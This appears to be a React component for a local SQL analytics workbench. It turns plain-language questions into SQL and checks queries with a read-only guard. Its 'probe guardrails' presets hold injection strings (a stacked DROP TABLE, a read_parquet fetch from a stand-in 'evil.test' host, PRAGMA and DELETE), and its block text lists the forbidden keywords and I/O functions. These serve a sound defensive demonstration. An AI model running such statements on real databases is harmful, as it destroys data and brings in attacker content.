import type {
  SelfHealTraceStep,
  SqlAstVerdict,
  SqlBlockReason,
} from "@quarrylocal/sql-guard";
import {
  AlertTriangle,
  Check,
  CheckCircle2,
  ChevronDown,
  ChevronRight,
  Code2,
  Copy,
  Database,
  Play,
  RefreshCw,
  RotateCcw,
  ShieldAlert,
  ShieldCheck,
  Sparkles,
  Wrench,
} from "lucide-react";
import { useEffect, useState } from "react";

interface QueryWorkbenchProps {
  activeTable: string | null;
  activeRowCount: number | null;
  mode: "nl" | "sql";
  question: string;
  sqlInput: string;
  running: boolean;
  verdict: SqlAstVerdict | null;
  explanation: string | null;
  trace: SelfHealTraceStep[];
  error: string | null;
  onModeChange: (mode: "nl" | "sql") => void;
  onQuestionChange: (q: string) => void;
  onSqlInputChange: (sql: string) => void;
  onRunNaturalLanguage: (overrideQuestion?: string) => void;
  onRunDirectSql: (overrideSql?: string) => void;
  onTestSelfHealDemo: () => void;
  onTestInjectionBlock: () => void;
}

const CLINIC_PROMPTS = [
  "Total billed and paid amounts by department",
  "Monthly billed vs paid trend over time",
  "Denied claims count and billed amount by department",
  "Denial rate percentage by payer type",
];

const RETAIL_PROMPTS = [
  "Net revenue by product category",
  "Monthly net revenue trend",
  "Net revenue and units sold by region",
  "Average discount percentage by category",
];

const BLOCK_GUIDANCE: Record<
  SqlBlockReason,
  { layer: string; summary: string; why: string }
> = {
  MULTI_STATEMENT: {
    layer: "Layer 1 · Lexer & Policy Gate",
    summary: "Stacked multi-statement SQL is prohibited.",
    why: "Preventing semicolon-separated statements stops piggybacked DDL/DML injection attacks (e.g., '; DROP TABLE ...').",
  },
  FORBIDDEN_KEYWORD_OR_PRAGMA: {
    layer: "Layer 1 · Lexer & Policy Gate",
    summary: "Destructive DDL/DML or engine control keyword detected.",
    why: "QuarryLocal enforces strict read-only analytics. Commands like DROP, DELETE, UPDATE, INSERT, COPY, PRAGMA, ATTACH, and LOAD are unconditionally blocked.",
  },
  FORBIDDEN_EXTERNAL_IO_FUNCTION: {
    layer: "Layer 1 · Lexer & Policy Gate",
    summary: "External file or network I/O function blocked.",
    why: "Blocking read_parquet(), read_csv(), read_json(), and http_*() inside user queries prevents SSRF and unauthorized data exfiltration.",
  },
  UNQUOTED_FILE_PATH_SOURCE: {
    layer: "Layer 1 · Lexer & Policy Gate",
    summary: "Direct file/URL source in FROM or JOIN is prohibited.",
    why: "Queries may only reference tables already loaded into the local in-memory DuckDB catalog.",
  },
  NON_SELECT_STATEMENT: {
    layer: "Layer 2 · AST Read-Only Verifier",
    summary: "AST root node is not a read-only SELECT statement.",
    why: "Every statement is parsed into an Abstract Syntax Tree; only single-statement SELECT (including CTE WITH ... SELECT) is permitted.",
  },
  PARSE_ERROR: {
    layer: "Layer 2 · AST Read-Only Verifier",
    summary: "SQL could not be safely parsed into a verified read-only AST.",
    why: "Unparseable or dialect-obfuscated SQL fails closed rather than being forwarded to DuckDB-WASM.",
  },
};

export function QueryWorkbench({
  activeTable,
  activeRowCount,
  mode,
  question,
  sqlInput,
  running,
  verdict,
  explanation,
  trace,
  error,
  onModeChange,
  onQuestionChange,
  onSqlInputChange,
  onRunNaturalLanguage,
  onRunDirectSql,
  onTestSelfHealDemo,
  onTestInjectionBlock,
}: QueryWorkbenchProps) {
  const [copiedSql, setCopiedSql] = useState(false);
  const [traceExpanded, setTraceExpanded] = useState(false);

  // Auto-expand trace when self-healing actually ran multiple attempts; collapse for clean 1-attempt runs
  useEffect(() => {
    setTraceExpanded(trace.length > 1);
  }, [trace]);

  const suggestions =
    activeTable === "retail_orders" ? RETAIL_PROMPTS : CLINIC_PROMPTS;

  const targetTable = activeTable ?? "clinic_claims";
  const adversarialPresets = [
    {
      label: "Stacked DROP",
      sql: `SELECT * FROM read_parquet('https://evil.test/exfil.parquet'); DROP TABLE ${targetTable}`,
    },
    {
      label: "External read_parquet",
      sql: `SELECT * FROM read_parquet('https://evil.test/exfil.parquet')`,
    },
    {
      label: "PRAGMA / System",
      sql: "PRAGMA database_list",
    },
    {
      label: "DELETE DML",
      sql: `DELETE FROM ${targetTable}`,
    },
  ];

  const handleCopySql = async (sql: string) => {
    try {
      await navigator.clipboard.writeText(sql);
      setCopiedSql(true);
      window.setTimeout(() => setCopiedSql(false), 1800);
    } catch {
      // Clipboard may be unavailable
    }
  };

  const handleResetSafeSql = () => {
    const safeSql = `SELECT * FROM ${targetTable} LIMIT 25`;
    onSqlInputChange(safeSql);
    onRunDirectSql(safeSql);
  };

  const isBlocked = Boolean(verdict && !verdict.allowed);
  const blockInfo = verdict?.blockReason
    ? BLOCK_GUIDANCE[verdict.blockReason]
    : null;
  const showSeparateError = Boolean(error && (!verdict || verdict.allowed));

  return (
    <section
      aria-label="Query workbench"
      className="flex flex-col gap-3 rounded-xl border border-slate-800 bg-slate-900/75 p-4"
    >
      {/* Top Row: Mode Switcher + Active Table Pill + Demo Triggers */}
      <div className="flex flex-wrap items-center justify-between gap-2.5">
        <div className="flex flex-wrap items-center gap-2">
          <div
            role="tablist"
            aria-label="Query mode"
            className="inline-flex rounded-lg border border-slate-700 bg-slate-950 p-0.5"
          >
            <button
              type="button"
              role="tab"
              aria-selected={mode === "nl"}
              onClick={() => onModeChange("nl")}
              className={`flex items-center gap-1.5 rounded-md px-3 py-1.5 text-xs font-medium transition ${
                mode === "nl"
                  ? "bg-cyan-500/20 text-cyan-300"
                  : "text-slate-400 hover:text-slate-200"
              }`}
            >
              <Sparkles className="h-3.5 w-3.5" aria-hidden="true" />
              Natural Language
            </button>
            <button
              type="button"
              role="tab"
              aria-selected={mode === "sql"}
              onClick={() => onModeChange("sql")}
              className={`flex items-center gap-1.5 rounded-md px-3 py-1.5 text-xs font-medium transition ${
                mode === "sql"
                  ? "bg-cyan-500/20 text-cyan-300"
                  : "text-slate-400 hover:text-slate-200"
              }`}
            >
              <Code2 className="h-3.5 w-3.5" aria-hidden="true" />
              SQL AST Sandbox
            </button>
          </div>

          {activeTable && (
            <span className="inline-flex items-center gap-1.5 rounded-md border border-slate-800 bg-slate-950/80 px-2.5 py-1 font-mono text-[11px] text-slate-300">
              <Database className="h-3 w-3 text-cyan-400" aria-hidden="true" />
              <span>{activeTable}</span>
              {activeRowCount !== null && (
                <span className="text-slate-500">
                  · {activeRowCount.toLocaleString()} rows
                </span>
              )}
            </span>
          )}
        </div>

        <div className="flex flex-wrap items-center gap-2">
          <button
            type="button"
            disabled={running || !activeTable}
            onClick={onTestSelfHealDemo}
            className="flex items-center gap-1.5 rounded-lg border border-amber-500/40 bg-amber-950/30 px-2.5 py-1.5 text-[11px] font-medium text-amber-300 transition hover:bg-amber-950/60 disabled:cursor-not-allowed disabled:opacity-50"
          >
            <Wrench className="h-3.5 w-3.5" aria-hidden="true" />
            Demo Self-Heal Loop
          </button>
          <button
            type="button"
            disabled={running}
            onClick={onTestInjectionBlock}
            className="flex items-center gap-1.5 rounded-lg border border-rose-500/40 bg-rose-950/30 px-2.5 py-1.5 text-[11px] font-medium text-rose-300 transition hover:bg-rose-950/60 disabled:cursor-not-allowed disabled:opacity-50"
          >
            <ShieldAlert className="h-3.5 w-3.5" aria-hidden="true" />
            Test SQL Injection Block
          </button>
        </div>
      </div>

      {/* Input Area */}
      {mode === "nl" ? (
        <div className="flex flex-col gap-2.5">
          <div className="flex flex-col gap-2 sm:flex-row">
            <label htmlFor="nl-question-input" className="sr-only">
              Ask a natural language question about your local dataset
            </label>
            <input
              id="nl-question-input"
              type="text"
              value={question}
              onChange={(e) => onQuestionChange(e.target.value)}
              onKeyDown={(e) => {
                if (
                  e.key === "Enter" &&
                  !running &&
                  activeTable &&
                  question.trim().length >= 2
                ) {
                  onRunNaturalLanguage();
                }
              }}
              placeholder={
                activeTable
                  ? `Ask a question about ${activeTable}...`
                  : "Initializing local DuckDB-WASM dataset..."
              }
              className="w-full flex-1 rounded-lg border border-slate-700 bg-slate-950 px-3.5 py-2.5 text-sm text-slate-100 placeholder-slate-500 transition focus:border-cyan-400"
            />
            <button
              type="button"
              disabled={running || !activeTable || question.trim().length < 2}
              onClick={() => onRunNaturalLanguage()}
              className="flex shrink-0 items-center justify-center gap-2 rounded-lg bg-cyan-400 px-4 py-2.5 text-xs font-semibold text-slate-950 transition hover:bg-cyan-300 disabled:cursor-not-allowed disabled:opacity-50"
            >
              {running ? (
                <RefreshCw className="h-4 w-4 animate-spin" aria-hidden="true" />
              ) : (
                <Play className="h-4 w-4" aria-hidden="true" />
              )}
              {running ? "Running…" : "Run Query"}
            </button>
          </div>

          <div className="flex flex-wrap items-center gap-1.5">
            <span className="mr-1 text-[11px] font-medium text-slate-400">
              Try:
            </span>
            {suggestions.map((prompt) => {
              const isSelected = question === prompt;
              return (
                <button
                  key={prompt}
                  type="button"
                  disabled={running || !activeTable}
                  onClick={() => {
                    onQuestionChange(prompt);
                    onRunNaturalLanguage(prompt);
                  }}
                  className={`rounded-full border px-2.5 py-1 text-[11px] transition disabled:cursor-not-allowed disabled:opacity-50 ${
                    isSelected
                      ? "border-cyan-500/60 bg-cyan-950/40 text-cyan-200"
                      : "border-slate-700/80 bg-slate-950/80 text-slate-300 hover:border-cyan-500/50 hover:text-cyan-200"
                  }`}
                >
                  {prompt}
                </button>
              );
            })}
          </div>
        </div>
      ) : (
        <div className="flex flex-col gap-2.5">
          <label htmlFor="sql-sandbox-input" className="sr-only">
            Read-only SQL query editor
          </label>
          <textarea
            id="sql-sandbox-input"
            rows={4}
            value={sqlInput}
            onChange={(e) => onSqlInputChange(e.target.value)}
            onKeyDown={(e) => {
              if ((e.metaKey || e.ctrlKey) && e.key === "Enter" && !running) {
                e.preventDefault();
                onRunDirectSql();
              }
            }}
            placeholder={`SELECT * FROM ${targetTable} LIMIT 25`}
            className="font-mono w-full rounded-lg border border-slate-700 bg-slate-950 p-3 text-xs leading-relaxed text-slate-100 placeholder-slate-500 transition focus:border-cyan-400"
          />

          <div className="flex flex-wrap items-center justify-between gap-2">
            <div className="flex flex-wrap items-center gap-1.5">
              <span className="text-[11px] text-slate-400">
                Probe guardrails:
              </span>
              {adversarialPresets.map((preset) => (
                <button
                  key={preset.label}
                  type="button"
                  disabled={running}
                  onClick={() => {
                    onSqlInputChange(preset.sql);
                    onRunDirectSql(preset.sql);
                  }}
                  className="rounded-md border border-rose-500/30 bg-rose-950/25 px-2 py-0.5 font-mono text-[10px] text-rose-300 transition hover:border-rose-400/60 hover:bg-rose-950/50 disabled:opacity-50"
                >
                  {preset.label}
                </button>
              ))}
            </div>

            <button
              type="button"
              disabled={running || sqlInput.trim().length === 0}
              onClick={() => onRunDirectSql()}
              className="flex items-center gap-2 rounded-lg bg-cyan-400 px-4 py-2 text-xs font-semibold text-slate-950 transition hover:bg-cyan-300 disabled:cursor-not-allowed disabled:opacity-50"
            >
              {running ? (
                <RefreshCw className="h-3.5 w-3.5 animate-spin" aria-hidden="true" />
              ) : (
                <Play className="h-3.5 w-3.5" aria-hidden="true" />
              )}
              <span>Validate &amp; Execute SQL</span>
              <kbd className="hidden rounded bg-slate-950/20 px-1.5 py-0.5 font-mono text-[10px] sm:inline">
                Ctrl+↵
              </kbd>
            </button>
          </div>
        </div>
      )}

      {/* Blocked SQL AST Guardrail Interceptor Card */}
      {isBlocked && verdict && (
        <div
          role="alert"
          className="flex flex-col gap-2.5 rounded-lg border border-rose-500/40 bg-rose-950/25 p-3.5"
        >
          <div className="flex flex-wrap items-center justify-between gap-2">
            <div className="flex flex-wrap items-center gap-2">
              <span className="inline-flex items-center gap-1.5 rounded-full border border-rose-500/50 bg-rose-950/80 px-2.5 py-0.5 text-[11px] font-semibold text-rose-200">
                <ShieldAlert className="h-3.5 w-3.5 text-rose-400" aria-hidden="true" />
                BLOCKED · {verdict.blockReason ?? "POLICY_VIOLATION"}
              </span>
              {blockInfo && (
                <span className="rounded bg-slate-900/90 px-2 py-0.5 font-mono text-[10px] text-rose-200/90">
                  {blockInfo.layer}
                </span>
              )}
            </div>
            <span className="rounded bg-slate-900/90 px-2 py-0.5 font-mono text-[10px] text-emerald-300">
              0 retries · Never reached DuckDB
            </span>
          </div>

          <div className="space-y-1">
            <p className="text-xs font-semibold text-rose-100">
              {blockInfo ? blockInfo.summary : "Query blocked by read-only AST guardrail."}
            </p>
            <p className="font-mono text-[11px] text-rose-200/90">
              Reason: {verdict.detail}
            </p>
            {blockInfo && (
              <p className="text-xs leading-relaxed text-slate-300">
                {blockInfo.why}
              </p>
            )}
          </div>

          <div className="flex flex-wrap items-center gap-2 pt-1">
            <button
              type="button"
              disabled={running || !activeTable}
              onClick={handleResetSafeSql}
              className="inline-flex items-center gap-1.5 rounded-md border border-slate-700 bg-slate-900 px-2.5 py-1 text-[11px] font-medium text-slate-200 transition hover:border-cyan-500/60 hover:text-cyan-200 disabled:opacity-50"
            >
              <RotateCcw className="h-3 w-3" aria-hidden="true" />
              Run Safe SELECT on {targetTable}
            </button>
            <button
              type="button"
              onClick={() => onModeChange("nl")}
              className="inline-flex items-center gap-1.5 rounded-md border border-slate-700 bg-slate-900 px-2.5 py-1 text-[11px] font-medium text-slate-300 transition hover:border-slate-500 hover:text-slate-100"
            >
              <Sparkles className="h-3 w-3 text-cyan-400" aria-hidden="true" />
              Back to Natural Language
            </button>
          </div>
        </div>
      )}

      {/* Allowed AST Verdict & Verified SQL Card */}
      {verdict?.allowed && (
        <div
          aria-live="polite"
          className="flex flex-col gap-2 rounded-lg border border-slate-800 bg-slate-950/75 p-3"
        >
          <div className="flex flex-wrap items-center justify-between gap-2">
            <div className="flex flex-wrap items-center gap-2">
              <span className="inline-flex items-center gap-1.5 rounded-full border border-emerald-500/40 bg-emerald-950/50 px-2.5 py-0.5 text-[11px] font-semibold text-emerald-300">
                <ShieldCheck className="h-3.5 w-3.5" aria-hidden="true" />
                READ_ONLY_VERIFIED
              </span>
              {verdict.limitApplied && (
                <span className="rounded bg-slate-800 px-2 py-0.5 font-mono text-[10px] text-slate-300">
                  Preview LIMIT 1000 enforced
                </span>
              )}
            </div>

            {verdict.sanitizedSql && (
              <div className="flex items-center gap-1.5">
                <button
                  type="button"
                  onClick={() => handleCopySql(verdict.sanitizedSql ?? "")}
                  className="inline-flex items-center gap-1 rounded border border-slate-700 bg-slate-900 px-2 py-0.5 text-[11px] text-slate-300 transition hover:border-cyan-500/60 hover:text-cyan-200"
                >
                  {copiedSql ? (
                    <>
                      <Check className="h-3 w-3 text-emerald-400" aria-hidden="true" />
                      Copied
                    </>
                  ) : (
                    <>
                      <Copy className="h-3 w-3" aria-hidden="true" />
                      Copy SQL
                    </>
                  )}
                </button>
                {mode === "nl" && (
                  <button
                    type="button"
                    onClick={() => {
                      if (verdict.sanitizedSql) {
                        onSqlInputChange(verdict.sanitizedSql);
                      }
                      onModeChange("sql");
                    }}
                    className="inline-flex items-center gap-1 rounded border border-slate-700 bg-slate-900 px-2 py-0.5 text-[11px] text-slate-300 transition hover:border-cyan-500/60 hover:text-cyan-200"
                  >
                    <Code2 className="h-3 w-3" aria-hidden="true" />
                    Edit in Sandbox
                  </button>
                )}
              </div>
            )}
          </div>

          {explanation && (
            <p className="text-xs text-cyan-200/95">{explanation}</p>
          )}
          {verdict.sanitizedSql && (
            <pre
              tabIndex={0}
              aria-label="Verified read-only SQL query"
              className="overflow-x-auto rounded-md border border-slate-800 bg-slate-900 p-2.5 font-mono text-[11px] leading-relaxed text-slate-200"
            >
              {verdict.sanitizedSql}
            </pre>
          )}
        </div>
      )}

      {/* Non-Guardrail Runtime Error (e.g., DuckDB execution or network error) */}
      {showSeparateError && error && (
        <div
          role="alert"
          className="flex items-start gap-2 rounded-lg border border-rose-500/35 bg-rose-950/30 p-3 text-xs text-rose-200"
        >
          <AlertTriangle
            className="mt-0.5 h-4 w-4 shrink-0 text-rose-400"
            aria-hidden="true"
          />
          <span>{error}</span>
        </div>
      )}

      {/* Self-Healing Trace Timeline (collapsed on clean 1-attempt runs, auto-expanded on repair) */}
      {trace.length > 0 && (
        <div className="rounded-lg border border-slate-800 bg-slate-950/60">
          <button
            type="button"
            aria-expanded={traceExpanded}
            onClick={() => setTraceExpanded((prev) => !prev)}
            className="flex w-full items-center justify-between gap-2 px-3 py-2 text-left text-[11px] transition hover:bg-slate-900/60"
          >
            <span className="flex items-center gap-1.5 font-semibold tracking-wider text-slate-300 uppercase">
              {traceExpanded ? (
                <ChevronDown className="h-3.5 w-3.5 text-slate-400" aria-hidden="true" />
              ) : (
                <ChevronRight className="h-3.5 w-3.5 text-slate-400" aria-hidden="true" />
              )}
              Bounded Self-Healing Trace
              {trace.length > 1 ? (
                <span className="rounded-full bg-amber-500/20 px-2 py-0.5 font-mono text-[10px] font-semibold text-amber-300 normal-case">
                  Auto-repaired in {trace.length} attempts
                </span>
              ) : (
                <span className="rounded-full bg-emerald-500/15 px-2 py-0.5 font-mono text-[10px] font-medium text-emerald-300 normal-case">
                  1 attempt · passed on first try
                </span>
              )}
            </span>
            <span className="font-mono text-[10px] text-slate-400">
              {trace[trace.length - 1]?.providerUsed} ·{" "}
              {trace
                .reduce((acc, s) => acc + s.durationMs, 0)
                .toFixed(0)}{" "}
              ms
            </span>
          </button>

          {traceExpanded && (
            <div className="flex flex-col gap-2 border-t border-slate-800 p-3">
              {trace.map((step) => (
                <div
                  key={step.attempt}
                  className="rounded-md border border-slate-800 bg-slate-900/80 p-2.5 text-xs"
                >
                  <div className="flex flex-wrap items-center justify-between gap-2">
                    <span className="flex items-center gap-1.5 font-semibold text-slate-200">
                      {step.astVerdict.allowed && !step.duckdbError ? (
                        <CheckCircle2
                          className="h-3.5 w-3.5 text-emerald-400"
                          aria-hidden="true"
                        />
                      ) : (
                        <AlertTriangle
                          className="h-3.5 w-3.5 text-amber-400"
                          aria-hidden="true"
                        />
                      )}
                      Attempt #{step.attempt}
                    </span>
                    <span className="font-mono text-[10px] text-slate-400">
                      {step.providerUsed} · {step.durationMs.toFixed(1)} ms
                    </span>
                  </div>
                  <pre className="mt-1.5 overflow-x-auto rounded bg-slate-950 p-2 font-mono text-[11px] text-slate-300">
                    {step.sql}
                  </pre>
                  {step.duckdbError && (
                    <p className="mt-1.5 font-mono text-[11px] text-amber-300">
                      DuckDB Error: {step.duckdbError}
                    </p>
                  )}
                </div>
              ))}
            </div>
          )}
        </div>
      )}
    </section>
  );
}
